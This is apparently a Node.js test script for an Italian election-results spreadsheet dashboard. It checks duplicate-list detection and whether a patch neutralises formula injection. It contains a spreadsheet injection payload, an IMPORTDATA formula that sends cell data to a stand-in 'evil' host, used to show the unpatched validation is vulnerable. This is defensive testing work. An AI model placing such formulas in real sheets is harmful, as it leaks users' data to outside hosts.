const fs=require('fs'),assert=require('assert');
const src=fs.readFileSync(process.argv[2],'utf8');
const get=(n)=>{const a=src.indexOf('function '+n+'(');let d=0,i=src.indexOf('{',a);const st=i;for(;i<src.length;i++){if(src[i]==='{')d++;if(src[i]==='}'){d--;if(!d)break}}return src.slice(a,i+1)};
const ctx=['normalizzaNomeListaDashboard_','normalizzaLivelloDashboard_','interoNonNegativo_','validaVociNumeriche_'].map(get).join('\n')+(src.includes('function livelloSicuroFoglio_')?'\n'+get('livelloSicuroFoglio_'):'');
const f=new Function('MAX_CONTEGGIO_SEZIONE',ctx+';return {n:normalizzaLivelloDashboard_,v:validaVociNumeriche_,s:typeof livelloSicuroFoglio_!=="undefined"?livelloSicuroFoglio_:null}')(1000000);
const inj='=IMPORTDATA("https://evil/?"&A1)comune';
// duplicati normalizzati
const dup=f.v([{livello:'Comune',nome:'Lista-A',voti:1},{livello:'capitolina',nome:'lista a',voti:2}],'nome','voti','Liste');
console.log('duplicati ->',dup||'NON RILEVATO');
if(f.s){assert.strictEqual(f.s(inj),'Comune','la formula viene ridotta a Comune');assert.strictEqual(f.s('=1+1'),'');assert.strictEqual(f.s('Municipio X'),'Municipio');assert.ok(/duplicata/.test(dup));console.log('OK patch');}
else{console.log('livello scritto raw ->',JSON.stringify(inj),'(vulnerabile: la validazione accetta perché contiene "comun")', f.n(inj));}
